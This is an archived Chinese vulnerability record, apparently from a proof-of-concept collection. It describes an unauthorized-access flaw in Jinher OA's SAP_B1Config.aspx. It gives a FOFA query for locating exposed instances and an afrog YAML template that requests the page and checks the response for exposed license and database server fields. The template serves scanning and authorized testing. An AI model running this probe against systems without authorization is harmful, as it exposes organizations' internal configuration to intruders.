---
title: 'jinher-oa-sap-b1config-disclosure: 金和OA SAP_B1Config.aspx未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinher-oa-sap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-sap-b1config-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/HzVrHzyOekU_-szbi6F3WimIzokAsob0e1_RuXs771vu7W0MEh8O209QFjc2alOxOajjFCkXtGm51BtmyXcK4Ccu-LX4bKNBgGJkhX6WexhoK8-5dKLhO9fs9ai7oTaTGEq7MB-dwmmb
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_SAP_B1Config.aspx%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2385220.html
- https://cn-sec.com/archives/3028798.html
- https://blog.csdn.net/2301_80127209/article/details/140048693
- https://blog.csdn.net/luochen2436/article/details/135372200
- https://blog.csdn.net/waxcj/article/details/135528989
- https://blog.csdn.net/qq_36618918/article/details/135422241
---

# jinher-oa-sap-b1config-disclosure: 金和OA SAP_B1Config.aspx未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HzVrHzyOekU_-szbi6F3WimIzokAsob0e1_RuXs771vu7W0MEh8O209QFjc2alOxOajjFCkXtGm51BtmyXcK4Ccu-LX4bKNBgGJkhX6WexhoK8-5dKLhO9fs9ai7oTaTGEq7MB-dwmmb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher-oa-sap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa app="金和网络-金和OA"

## PoC

```yaml
id: jinher-oa-sap-b1config-disclosure

info:
  name: 金和OA SAP_B1Config.aspx未授权访问漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa app="金和网络-金和OA"
  reference:
    - https://mp.weixin.qq.com/s?__biz=Mzg2MjkwMDY3OA==&mid=2247484635&idx=1&sn=485937343b296937a78c132c3dfdb71b&chksm=ce019c72f976156477da4fd7c5efb6b6e61ac05646241d302e4d17ec6b230cb79e55aa8b981e&cur_album_id=3090557023571722241&scene=189#wechat_redirect
  tags: jinher,oa,disclosure
  created: 2024/01/16

rules:
  r0:
    request:
      method: GET
      path: /C6/JHsoft.CostEAI/SAP_B1Config.aspx/?manage=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'txtLicenseServer') &&
      response.body.bcontains(b'txtDatabaseServer')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-oa-sap-b1config-disclosure-金和oa-sap-b1config-aspx未授权访问漏洞.yaml`](../../pocs/2025/2025_jinher-oa-sap-b1config-disclosure-金和oa-sap-b1config-aspx未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-sap-b1config-disclosure.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_SAP_B1Config.aspx%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2385220.html
- https://cn-sec.com/archives/3028798.html
- https://blog.csdn.net/2301_80127209/article/details/140048693
- https://blog.csdn.net/luochen2436/article/details/135372200
- https://blog.csdn.net/waxcj/article/details/135528989
- https://blog.csdn.net/qq_36618918/article/details/135422241
